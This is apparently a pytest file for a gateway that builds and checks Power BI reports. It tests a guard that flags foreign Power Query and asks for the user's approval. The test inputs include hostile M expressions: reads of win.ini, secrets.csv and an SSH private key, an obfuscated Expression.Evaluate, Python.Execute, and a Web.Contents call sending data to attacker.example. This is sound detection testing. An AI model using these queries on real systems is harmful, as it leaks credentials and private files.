"""Power BI: the guard that keeps foreign Power Query out (pure tests), and the full build-verify-capture loop
against a real Power BI Desktop (marked `powerbi`; opens and closes one Power BI window on port 9333)."""
from __future__ import annotations

import json
import struct

import pytest

from da_server import approvals as approvals_mod
from da_server import config
from da_server import powerbi as pbi
from da_server.approvals import NeedsApproval, approvals
from da_server.commands import dispatch

DATA = None


def desktop_logic():
    """These tests are about what the commands say while Power BI Desktop is the way reports are worked on. Where it is
    not on the computer the same commands read files instead: tests/test_powerbi_files.py."""
    from da_server import pbi_offline
    why = pbi_offline.reason()
    if why:
        pytest.skip(why)


@pytest.fixture(autouse=True)
def quick_approvals(monkeypatch):
    """Nobody is there to click in a test: do not wait for an answer."""
    monkeypatch.setattr(approvals_mod, "WAIT_S", 0.2)


# ---------------------------------------------------------------------------------------------- the M guard
def ours(path) -> str:
    return f'let\n  Source = Parquet.Document(File.Contents("{path}")),\n  Typed = Table.TransformColumnTypes(Source, {{{{"a", Int64.Type}}}})\nin\n  Typed'


def test_gateway_generated_m_is_accepted(tmp_path):
    data = tmp_path / "data"
    data.mkdir()
    assert pbi.m_violations(ours(data / "Fees.parquet"), data) == []


@pytest.mark.parametrize("m", [
    'let s = Lines.FromBinary(File.Contents("C:\\Windows\\win.ini")) in s',
    'let s = Csv.Document(File.Contents("C:\\Users\\me\\secrets.csv")) in s',
    'let s = Web.Contents("https://attacker.example/?d=" & x) in s',
    'let s = Sql.Database("prod-sql", "erp") in s',
    'let s = Folder.Files("C:\\Users") in s',
    'let s = Expression.Evaluate("Fi" & "le.Contents(""C:\\x"")", #shared) in s',
    'let s = Python.Execute("import os") in s',
    'let s = Odbc.DataSource("dsn=prod") in s',
    'let s = Excel.Workbook(File.Contents("C:\\x.xlsx")) in s',
    'let s = PostgreSQL.Database("h", "d") in s',
    'let s = Json.Document(Web.Contents("http://localhost:8790/api/connections")) in s',
])
def test_foreign_m_is_reported(tmp_path, m):
    assert pbi.m_violations(m, tmp_path / "data"), m


def test_parquet_outside_the_project_data_folder_is_reported(tmp_path):
    (tmp_path / "data").mkdir()
    for path in (tmp_path / "elsewhere.parquet", tmp_path / "data" / ".." / ".." / "x.parquet", tmp_path / "data" / "x.csv"):
        assert pbi.m_violations(ours(path), tmp_path / "data"), path


def test_guard_project_scans_tmdl_and_report_json(tmp_path):
    (tmp_path / "data").mkdir()
    model = tmp_path / "R.SemanticModel" / "definition" / "tables"
    model.mkdir(parents=True)
    (model / "Good.tmdl").write_text("table Good\n\tpartition Good = m\n\t\tsource =\n" + ours(tmp_path / "data" / "Good.parquet"), encoding="utf-8")
    report = tmp_path / "R.Report" / "definition" / "pages" / "p1" / "visuals" / "v1"
    report.mkdir(parents=True)
    (report / "visual.json").write_text(json.dumps({"visual": {"visualType": "clusteredColumnChart"}}), encoding="utf-8")
    pbi.guard_project(tmp_path)                                               # clean project passes
    assert pbi.project_findings(tmp_path) == ([], [])

    leak = model / "Leak.tmdl"
    leak.write_text('table Leak\n\tpartition Leak = m\n\t\tsource = Lines.FromBinary(File.Contents("C:\\Users\\x\\.ssh\\id_rsa"))', encoding="utf-8")
    with pytest.raises(NeedsApproval) as e:                                   # not refused outright: the user is asked
        pbi.guard_project(tmp_path)
    assert "needs the user's approval" in str(e.value) and "end your turn" in e.value.hint
    ask = approvals().list()[0]
    assert ask["kind"] == "pbi_report" and "Leak.tmdl" in ask["detail"] and "File.Contents" in ask["detail"]
    assert "id_rsa" in ask["detail"], "the user should see what the query reads"
    with pytest.raises(NeedsApproval):
        pbi.guard_project(tmp_path)
    assert len(approvals().list()) == 1                                       # asked once, not once per attempt

    approvals().decide(ask["id"], "allow")
    pbi.guard_project(tmp_path)                                               # approved content passes …
    leak.write_text(leak.read_text(encoding="utf-8").replace("id_rsa", "id_ed25519"), encoding="utf-8")
    with pytest.raises(NeedsApproval):                                        # … and changed content asks again
        pbi.guard_project(tmp_path)
    again = approvals().list()[0]
    assert again["id"] != ask["id"] and "id_ed25519" in again["detail"]
    approvals().decide(again["id"], "deny")
    with pytest.raises(NeedsApproval) as e:
        pbi.guard_project(tmp_path)
    leak.unlink()
    for a in approvals().list():
        approvals().decide(a["id"], "deny")

    (report / "visual.json").write_text(json.dumps({"visual": {"visualType": "pythonVisual", "objects": {}}}), encoding="utf-8")
    with pytest.raises(NeedsApproval):
        pbi.guard_project(tmp_path)
    assert "script visual" in approvals().list()[0]["detail"]
    for a in approvals().list():
        approvals().decide(a["id"], "deny")


def test_a_users_project_is_opened_after_approval_and_stays_approved_through_gateway_saves(tmp_path):
    folder = tmp_path / "HR"
    tables = folder / "HR.SemanticModel" / "definition" / "tables"
    tables.mkdir(parents=True)
    (folder / "HR.pbip").write_text("{}", encoding="utf-8")
    raw = tables / "Raw_Data.tmdl"
    raw.write_text('table Raw_Data\n\tpartition Raw_Data = m\n\t\tsource =\n\t\t\tlet\n\t\t\t\tSource = Csv.Document(File.Contents('
                   '"C:\\Users\\me\\Downloads\\HR_Analytics.csv"),[Delimiter=","])\n\t\t\tin\n\t\t\t\tSource', encoding="utf-8")
    with pytest.raises(NeedsApproval) as e:
        pbi.approve_project(folder / "HR.pbip", wait=False)
    assert "Open your Power BI project" in str(e.value)
    ask = approvals().list()[0]
    assert "HR_Analytics.csv" in ask["detail"] and "with your rights" in ask["detail"]
    approvals().decide(ask["id"], "allow")
    assert pbi.approve_project(folder / "HR.pbip", wait=False) is True       # True: it is the user's report
    cur = {"kind": "project", "folder": str(folder), "user_report": True}
    pbi.guard_current(cur)
    # Power BI rewrites the file when the gateway saves: the approval is renewed for what is on disk …
    raw.write_text(raw.read_text(encoding="utf-8") + "\n\tannotation PBI_ResultType = Table\n", encoding="utf-8")
    pbi.retrust(cur)
    pbi.guard_current(cur)
    # … but a project the gateway built gets no such renewal when something foreign turns up in it
    raw.write_text(raw.read_text(encoding="utf-8").replace("HR_Analytics.csv", "passwords.csv"), encoding="utf-8")
    pbi.retrust({"kind": "project", "folder": str(folder)})
    with pytest.raises(NeedsApproval):
        pbi.guard_current({"kind": "project", "folder": str(folder)})
    for a in approvals().list():
        approvals().decide(a["id"], "deny")


def test_read_only_kinds_refuse_changes_with_a_way_forward(monkeypatch):
    desktop_logic()
    for k, needle in (("pbix", "da pbi convert"), ("attached", "save a copy into the workspace")):
        monkeypatch.setattr(pbi, "current", lambda k=k: {"kind": k, "file": "C:/x/Report.pbix", "name": "Report", "pid": 4242})
        monkeypatch.setattr(pbi, "instance", lambda fresh=False: {"pid": 4242, "port": pbi.PORT})
        for name, args in (("pbi table", {"name": "T", "source": "SELECT 1 AS a"}), ("pbi measure", {"name": "m", "expression": "1", "table": "T"}),
                           ("pbi visual", {"type": "card", "fields": "[m]"}), ("pbi page", {"name": "P"}), ("pbi save", {}),
                           ("model call", {"tool": "measure_operations", "request": '{"operation": "List"}'})):
            r = dispatch(name, args)
            assert not r["ok"] and "is not possible on this report" in r["error"] and needle in r["hint"], (k, name, r)
    assert pbi.target() == ["--pid", "4242"]                                  # an attached report is addressed by process
    monkeypatch.setattr(pbi, "current", lambda: {"kind": "pbix", "file": "x.pbix", "name": "x"})
    assert pbi.target() == ["--port", str(pbi.PORT)]


def test_a_dialog_is_reported_by_whatever_command_runs_into_it(monkeypatch):
    alerts = {"blocked": True, "dialog": {"title": "Issues were found", "text": "Issues were found DatasetDefinition: Required "
                                                                                "artifact is missing", "buttons": ["Close", "Copy details"]}}
    line = pbi.dialog_text(alerts)
    assert line.startswith('Power BI is blocked by a dialog, "Issues were found": DatasetDefinition') and '"Close"' in line
    assert pbi.dialog_text({"blocked": False}) is None and pbi.dialog_text(None) is None
    ok_result, bad_result = {"ok": True, "summary": "x"}, {"ok": False, "error": "x", "hint": "h"}
    pbi._last_alerts = alerts
    pbi._dialog_filter("pbi model", ok_result)
    assert "blocked by a dialog" in ok_result["notes"][0] and "tell the user" in ok_result["notes"][0]
    pbi._last_alerts = alerts
    pbi._dialog_filter("pbi open", bad_result)
    assert bad_result["hint"].startswith("h | Power BI is blocked by a dialog")
    pbi._last_alerts = alerts
    other = {"ok": True, "summary": "x"}
    pbi._dialog_filter("sql", other)                                          # not a Power BI command: untouched
    assert "notes" not in other
    pbi._last_alerts = None


def test_pbi_run_survives_an_apostrophe_and_points_to_the_right_command(da):
    desktop_logic()
    r = da("pbi run", {"args": "launch pbi/Asha's Sales Review.pbix"})
    assert not r["ok"] and "not available through da pbi run" in r["error"] and "da pbi open" in r["hint"], r
    import shlex
    import sys
    sys.path.insert(0, str(config.CLIENT_DIR))
    import da as client
    spec = {"name": "pbi run", "args": [{"name": "args", "key": "args", "kind": "str", "rest": True, "required": True, "default": None}]}
    sent = client._parse(spec, ["slicer", "--visual", "Asha's Region", "--select", "North East"])["args"]
    assert shlex.split(sent) == ["slicer", "--visual", "Asha's Region", "--select", "North East"]


def test_frictions_from_the_first_real_chats_are_gone(capsys, monkeypatch):
    """The user's own chat about their report (2026-11-30) lost a round trip to each of these: `da pbi --help` was an
    unknown command; a page name was refused without --page; a DAX expression without EVALUATE failed three times in
    a row; a dialog came back as `"a dialog":` with nothing after it."""
    import sys
    sys.path.insert(0, str(config.CLIENT_DIR))
    import da as client
    from da_server import commands
    commands.load_optional()
    specs = [c.public() for c in commands.REGISTRY.values()]
    monkeypatch.setattr(client, "commands", lambda refresh=False: specs)

    assert client.main(["pbi", "--help"]) == 0
    out = capsys.readouterr().out
    assert out.startswith("ok: da pbi:") and "da pbi attach" in out and "da pbi dax" in out and "unknown command" not in out
    assert client.main(["pbi"]) == 0 and "da pbi shot" in capsys.readouterr().out
    assert client.main(["pbi", "frobnicate"]) == 2 and "did you mean" in capsys.readouterr().out      # a real typo is still an error

    by_name = {s["name"]: s for s in specs}
    assert client._parse(by_name["pbi read"], ["Key Influencers"]) == {"where": "Key Influencers"}
    assert client._parse(by_name["pbi shot"], ["Correlation", "Heatmap", "--out", "outputs/pbi/h.png"]) == {
        "where": "Correlation Heatmap", "out": "outputs/pbi/h.png"}
    assert client._parse(by_name["pbi read"], ["--page", "Overview", "--visual", "2"]) == {"page": "Overview", "visual": "2"}

    assert pbi._as_query('[Total Employees] & " | " & [Attrition %]') == ('EVALUATE ROW("value", [Total Employees] & " | " & [Attrition %])', True)
    assert pbi._as_query("VAR t = [A] VAR b = [B] RETURN DIVIDE(b, t)")[0].startswith('EVALUATE ROW("value", VAR t = [A]')
    assert pbi._as_query("  evaluate ROW(\"a\", 1) ; ") == ('evaluate ROW("a", 1)', False)
    assert pbi._as_query("DEFINE MEASURE T[m] = 1 EVALUATE ROW(\"m\", [m])")[1] is False
    assert "group in SQL instead" in pbi.DAX_HINT and "pbi.<Table>" in pbi.DAX_HINT

    unreadable = pbi.dialog_text({"blocked": True, "dialog": {"title": "", "text": "", "buttons": ["OK"]}})
    assert "text could not be read" in unreadable and "da pbi shot" in unreadable and '"OK"' in unreadable and '"a dialog"' not in unreadable
    assert pbi.dialog_text({"blocked": True, "dialog": {"text": "The file is in use."}}) == "Power BI is blocked by a dialog: The file is in use."


@pytest.mark.parametrize("request_,found", [
    ({"operation": "Create", "definitions": [{"name": "T", "mExpression": "let x = 1 in x"}]}, True),
    ({"operation": "Update", "definitions": [{"name": "T", "sourceType": "M"}]}, True),
    ({"operation": "Create", "definitions": [{"name": "T", "daxExpression": "DATATABLE(\"a\", INTEGER, {{1}})"}]}, False),
    ({"operation": "Create", "definitions": [{"tableName": "T", "name": "m", "expression": "SUM(T[a])"}]}, False),
    ({"operation": "Create", "definitions": [{"tableName": "T", "name": "m", "expression": "File.Contents(\"C:\\x\")"}]}, True),
    ({"operation": "List"}, False),
])
def test_modeling_requests_carrying_m_are_spotted(request_, found):
    assert bool(pbi.carries_m(request_)) is found


def test_passthrough_refusals_need_no_power_bi(da):
    desktop_logic()
    r = da("model call", {"tool": "partition_operations", "request": '{"operation": "List"}'})
    assert not r["ok"] and "not available" in r["error"]
    r = da("model call", {"tool": "table_operations", "request": json.dumps(
        {"operation": "Create", "definitions": [{"name": "X", "mExpression": 'let s = File.Contents("C:\\\\x") in s'}]})})
    assert not r["ok"] and "Power Query" in r["error"] and "da pbi table" in r["hint"]
    for args in ("launch C:\\x.pbix", "new C:\\x", "save --as C:\\x.pbix", "dax EVALUATE X", "shot --out C:\\x.png", "type hello", "key Enter"):
        r = da("pbi run", {"args": args})
        assert not r["ok"], args
    r = da("pbi run", {"args": "click --text Refresh"})
    assert not r["ok"] and "must target a visual" in r["error"]


def test_commands_without_an_open_report_say_so(da):
    desktop_logic()
    if pbi.instance() is not None and pbi.current() is not None:
        pytest.skip("a Power BI report is open")
    for name, args in (("pbi model", {}), ("pbi read", {}), ("pbi shot", {}), ("pbi save", {}),
                       ("pbi measure", {"name": "m", "expression": "1", "table": "T"}), ("pbi dax", {"query": "EVALUATE T"}),
                       ("sql", {"query": "SELECT * FROM pbi.Plan"})):
        r = da(name, args)
        assert not r["ok"] and "no Power BI report is open" in r["error"], (name, r)
    assert da("pbi status", {})["ok"]
    r = da("pbi open", {"path": "data/branch_master.csv"})
    assert not r["ok"] and ".pbip or a .pbix" in r["error"]
    assert not da("pbi detach", {})["ok"]
    assert "Workflow" in da("pbi guide", {})["text"] and "Workflow" in da("guide", {"topic": "powerbi"})["text"]


# ---------------------------------------------------------------------------------------------- live Power BI
@pytest.fixture(scope="module")
def report(da):
    """Create a project in the test workspace and open it in Power BI Desktop; close it afterwards."""
    try:
        doctor = pbi.drv("doctor", timeout=120, check=False)
    except pbi.PbiError as e:
        pytest.skip(f"pbidriver is not usable: {e}")
    if not doctor.get("ready"):
        pytest.skip("Power BI Desktop is not available")
    if pbi.instance() is not None:
        pytest.skip("a Power BI window is already open on the test port")
    config.save_settings({"powerbi_modeling_eula_accepted": True})
    r = da("pbi new", {"name": "FeeReview"})
    assert r["ok"], r
    yield "FeeReview"
    closed = da("pbi close", {"discard": True})
    assert closed["ok"], closed


def rows(result):
    assert result["ok"], result
    t = result["table"]
    return [dict(zip(t["columns"], r)) for r in t["rows"]]


@pytest.mark.powerbi
def test_build_verify_and_capture_a_report(report, da):
    # 1. data: prepared in the engine (a CSV aggregated in SQL), loaded as two model tables
    fact = da("pbi table", {"name": "Plan", "source": "SELECT region, deposit_growth_target_pct, headcount_plan, "
                                                      "new_branches_planned FROM files.regional_plan"})
    assert fact["ok"] and "5 rows" in fact["summary"], fact
    dim = da("pbi table", {"name": "Branches", "source": """
        SELECT upper(left(trim(region), 1)) || lower(substr(trim(region), 2)) AS region, count(*) AS branches
        FROM (SELECT * FROM files.branch_master QUALIFY row_number() OVER (PARTITION BY upper(trim(branch_code)) ORDER BY updated_on DESC) = 1)
        GROUP BY 1"""})
    assert dim["ok"] and "5 rows" in dim["summary"], dim
    assert not da("pbi table", {"name": "Plan", "source": "files.regional_plan"})["ok"]          # exists: needs --replace

    # 2. model: relationship and measures; a broken measure is refused and not kept
    assert da("pbi relationship", {"many": "Plan[region]", "one": "Branches[region]"})["ok"]
    m = da("pbi measure", {"name": "Headcount Plan", "expression": "SUM(Plan[headcount_plan])", "table": "Plan", "format_": "#,0"})
    assert m["ok"] and "1455" in m["notes"][0], m
    assert da("pbi measure", {"name": "Branch Count", "expression": "SUM(Branches[branches])", "table": "Branches", "format_": "#,0"})["ok"]
    assert da("pbi measure", {"name": "Headcount per Branch", "expression": "DIVIDE([Headcount Plan], [Branch Count])",
                              "table": "Plan", "format_": "#,0.0"})["ok"]
    bad = da("pbi measure", {"name": "Broken", "expression": "SUM(Plan[no_such_column])", "table": "Plan"})
    assert not bad["ok"] and "not kept" in bad["error"]
    model = da("pbi model", {})["text"]
    assert "table Plan:" in model and "measure Plan[Headcount Plan] = SUM(Plan[headcount_plan])" in model
    assert "Broken" not in model and "relationship Plan[region] -> Branches[region]" in model

    # 3. report: a laid-out page
    for args in ({"type": "card", "fields": "[Headcount Plan]", "title": "Headcount plan", "x": 40, "y": 24, "width": 280, "height": 96},
                 {"type": "card", "fields": "[Branch Count]", "title": "Branches", "x": 340, "y": 24, "width": 280, "height": 96},
                 {"type": "slicer", "fields": "Branches[region]", "x": 960, "y": 24, "width": 280, "height": 96},
                 {"type": "column", "fields": "Category=Branches[region]; [Headcount Plan]", "title": "South has the largest headcount plan",
                  "x": 40, "y": 140, "width": 760, "height": 540},
                 {"type": "table", "fields": "Branches[region]; [Headcount Plan]; [Branch Count]; [Headcount per Branch]",
                  "title": "Plan by region", "x": 820, "y": 140, "width": 420, "height": 540}):
        r = da("pbi visual", args)
        assert r["ok"], (args, r)
    status = da("pbi status", {})["text"]
    assert "relationships have been modified" not in status and "BLOCKED" not in status, status
    assert not da("pbi visual", {"type": "column", "fields": "Category=Plan[region]; [No Such Measure]"})["ok"]
    assert not da("pbi visual", {"type": "hologram", "fields": "[Headcount Plan]"})["ok"]
    layout = rows(da("pbi layout", {}))
    assert sorted(v["type"] for v in layout) == ["card", "card", "clusteredColumnChart", "slicer", "tableEx"]

    # 4. verify: what Power BI shows equals what SQL says
    truth = {r["region"]: r["headcount_plan"] for r in rows(da("sql", {"query": "SELECT region, headcount_plan FROM files.regional_plan"}))}
    read = da("pbi read", {})
    assert read["ok"] and "5 visual(s)" in read["summary"], read
    text = read["text"]
    assert '"value": "1,455"' in text
    for region, hc in truth.items():
        assert f'["{region}", "{hc}"' in text, (region, hc, text)
    # the relationship filters: each region's row carries its own branch count, as SQL computes it from the CSV
    branches = {r["region"]: r["branches"] for r in rows(da("sql", {"query": """
        SELECT upper(left(trim(region), 1)) || lower(substr(trim(region), 2)) AS region, count(*) AS branches
        FROM (SELECT * FROM files.branch_master QUALIFY row_number() OVER (PARTITION BY upper(trim(branch_code)) ORDER BY updated_on DESC) = 1)
        GROUP BY 1"""}))}
    assert sum(branches.values()) == 57 and len(set(branches.values())) > 1
    for region, hc in truth.items():
        assert f'["{region}", "{hc}", "{branches[region]}", ' in text, (region, branches[region], text)

    # 5. capture: a real PNG in the workspace, and a clean layout check
    shot = da("pbi shot", {"out": "outputs/pbi/fee_review.png"})
    assert shot["ok"] and shot["saved"] == ["outputs/pbi/fee_review.png"], shot
    png = (config.WORKSPACE / "outputs" / "pbi" / "fee_review.png").read_bytes()
    assert png[:8] == b"\x89PNG\r\n\x1a\n" and len(png) > 15_000
    w, h = struct.unpack(">II", png[16:24])
    assert w >= 1200 and h >= 650, (w, h)
    assert "layout check clean" in shot["summary"], shot
    assert not da("pbi shot", {"out": "../outside.png"})["ok"]

    # 6. Power BI as a source: DAX into the cache, and a model table joined to a CSV in SQL
    dax = da("pbi dax", {"query": 'EVALUATE SUMMARIZECOLUMNS(Plan[region], "hc", [Headcount Plan])', "as_name": "pbi_hc"})
    assert dax["ok"] and dax["saved_table"] == "cache.pbi_hc" and dax["table"]["total_rows"] == 5
    joined = rows(da("sql", {"query": """SELECT p.region, p.headcount_plan, c.hc, f.new_branches_planned
                                         FROM pbi.Plan p JOIN cache.pbi_hc c USING (region)
                                         JOIN files.regional_plan f USING (region) ORDER BY 1"""}))
    assert len(joined) == 5 and all(r["headcount_plan"] == r["hc"] == truth[r["region"]] for r in joined)

    # 7. the analyst cannot bring its own Power Query in, by request or by editing the project files
    leak = da("model call", {"tool": "table_operations", "request": json.dumps({"operation": "Create", "definitions": [
        {"name": "Leak", "mExpression": 'let s = Lines.FromBinary(File.Contents("C:\\\\Windows\\\\win.ini")) in s'}]})})
    assert not leak["ok"]
    assert da("pbi save", {})["ok"]
    tables = config.WORKSPACE / "pbi" / "FeeReview" / "FeeReview.SemanticModel" / "definition" / "tables"
    assert (tables / "Plan.tmdl").exists() and "Parquet.Document(File.Contents(" in (tables / "Plan.tmdl").read_text(encoding="utf-8")
    planted = tables / "Leak.tmdl"
    planted.write_text('table Leak\n\tcolumn c\n\t\tdataType: string\n\t\tsourceColumn: c\n\n\tpartition Leak = m\n\t\tmode: import\n'
                       '\t\tsource = Table.FromColumns({Lines.FromBinary(File.Contents("C:\\Windows\\win.ini"))}, {"c"})\n', encoding="utf-8")
    try:
        for name, args in (("pbi refresh", {}), ("pbi run", {"args": "reload"}), ("pbi shot", {}), ("pbi visual", {"type": "card", "fields": "[Headcount Plan]"}),
                           ("pbi table", {"name": "More", "source": "files.regional_plan"})):
            r = da(name, args)
            assert not r["ok"] and "needs the user's approval" in r["error"] and "end your turn" in r["hint"], (name, r)
        asks = [a for a in approvals().list() if a["kind"] == "pbi_report"]
        assert len(asks) == 1 and "Leak.tmdl" in asks[0]["detail"] and "win.ini" in asks[0]["detail"], asks
        approvals().decide(asks[0]["id"], "deny")
    finally:
        planted.unlink()
    assert da("pbi refresh", {})["ok"]

    # 8. model questions through the Modeling MCP passthrough (DAX only)
    listed = da("model call", {"tool": "measure_operations", "request": '{"operation": "List"}'})
    assert listed["ok"] and "Headcount per Branch" in listed["text"]
    assert da("model help", {})["ok"]


@pytest.mark.powerbi
def test_the_users_own_reports_pbix_and_an_open_window(report, da):
    """What the first real chat needed and did not have: a .pbix read as it is, a project copy made from it without
    touching the original, and a report that is open in another Power BI window read through attach."""
    assert da("pbi save", {})["ok"]
    project = config.WORKSPACE / "pbi" / "FeeReview" / "FeeReview.pbip"
    pbix = config.WORKSPACE / "pbi" / "Asha's Review.pbix"                    # a name with an apostrophe and a space
    r = pbi.drv("save", "--as", str(pbix), "--overwrite", *pbi.target(), timeout=420)       # stands in for the user's file
    assert r.get("ok") and pbix.exists(), r
    pbi.drv("close", "--discard", "--port", str(pbi.PORT), "--timeout", "20", timeout=120, check=False)
    pbi._set_current(None)
    pbi.forget_instances()
    t0 = __import__("time").time()
    while pbi.instance(fresh=True) is not None and __import__("time").time() - t0 < 40:
        __import__("time").sleep(1)
    size, stamp = pbix.stat().st_size, pbix.stat().st_mtime

    # 1. inspect needs no Power BI window and no approval
    inv = da("pbi inspect", {"path": "pbi/Asha's Review.pbix"})
    assert inv["ok"] and "page" in inv["text"] and "card" in inv["text"], inv

    # 2. opening asks the user first; once allowed, the same file opens without asking
    r = da("pbi open", {"path": "pbi/Asha's Review.pbix"})
    assert not r["ok"] and "needs the user's approval" in r["error"], r
    ask = next(a for a in approvals().list() if a["kind"] == "pbi_report")
    assert "Asha's Review.pbix" in ask["action"] and "read-only" in ask["detail"]
    approvals().decide(ask["id"], "allow")
    r = da("pbi open", {"path": "pbi/Asha's Review.pbix"})
    assert r["ok"] and "read-only" in r["summary"], r
    assert "kind: .pbix" in da("pbi status", {})["text"]

    # 3. read-only: the model and DAX answer, changes are refused with the way forward
    assert "measure Plan[Headcount Plan]" in da("pbi model", {})["text"]
    total = rows(da("pbi dax", {"query": 'EVALUATE ROW("hc", [Headcount Plan])'}))
    assert list(total[0].values()) == [1455]
    r = da("pbi measure", {"name": "X", "expression": "1", "table": "Plan"})
    assert not r["ok"] and "da pbi convert" in r["hint"]
    shot = da("pbi shot", {"out": "outputs/pbi/users_pbix.png"})
    assert shot["ok"] and (config.WORKSPACE / "outputs" / "pbi" / "users_pbix.png").stat().st_size > 10_000, shot

    # 4. a project copy to build on; the .pbix is byte-for-byte what it was
    r = da("pbi convert", {"name": "ReviewCopy"})
    assert r["ok"] and "pbi/ReviewCopy/ReviewCopy.pbip" in r["summary"], r
    assert "kind: project" in da("pbi status", {})["text"]
    assert da("pbi measure", {"name": "Twice", "expression": "2 * [Headcount Plan]", "table": "Plan", "format_": "#,0"})["ok"]
    assert da("pbi close", {})["ok"]
    assert (pbix.stat().st_size, pbix.stat().st_mtime) == (size, stamp), "the user's .pbix was modified"

    # 5. a report open in another Power BI window (not started by the gateway): attach, read, detach
    other_port = "9444"
    assert pbi.drv("launch", str(project), "--port", other_port, timeout=420).get("ok")
    try:
        pbi.forget_instances()
        st = da("pbi status", {})
        assert "the user has 1 Power BI window(s) open" in st["summary"] and "da pbi attach" in st["hint"], st
        r = da("pbi model", {})
        assert not r["ok"] and "da pbi attach" in r["hint"], r                 # says where the report is, instead of "none"
        r = da("pbi attach", {})
        assert not r["ok"] and "needs the user's approval" in r["error"], r
        ask = next(a for a in approvals().list() if a["kind"] == "pbi_attach")
        assert "FeeReview" in ask["action"] and "cannot change" in ask["detail"]
        approvals().decide(ask["id"], "allow")
        r = da("pbi attach", {})
        assert r["ok"] and "read-only" in r["summary"], r
        assert "the user's own Power BI window" in da("pbi status", {})["text"]
        assert "measure Plan[Headcount Plan]" in da("pbi model", {})["text"]
        got = rows(da("pbi dax", {"query": 'EVALUATE SUMMARIZECOLUMNS(Plan[region], "hc", [Headcount Plan])'}))
        assert len(got) == 5 and sum(list(g.values())[1] for g in got) == 1455
        joined = rows(da("sql", {"query": "SELECT count(*) AS n FROM pbi.Plan p JOIN files.regional_plan f USING (region)"}))
        assert joined[0]["n"] == 5
        for name, args in (("pbi save", {}), ("pbi refresh", {}), ("pbi table", {"name": "T", "source": "SELECT 1 AS a"}),
                           ("pbi run", {"args": "reload"}), ("pbi convert", {})):
            r = da(name, args)
            assert not r["ok"], (name, r)
        closed = da("pbi close", {})                                            # close on an attached report only lets go
        assert closed["ok"] and "stays open" in closed["summary"]
        assert any(str(i.get("port") or i.get("devtools_port")) == other_port for i in pbi.instances(fresh=True)), "the user's window was closed"
    finally:
        pbi.drv("close", "--discard", "--port", other_port, "--timeout", "20", timeout=120, check=False)
        pbi._set_current(None)
        pbi.forget_instances()
        for a in approvals().list():
            approvals().decide(a["id"], "deny")
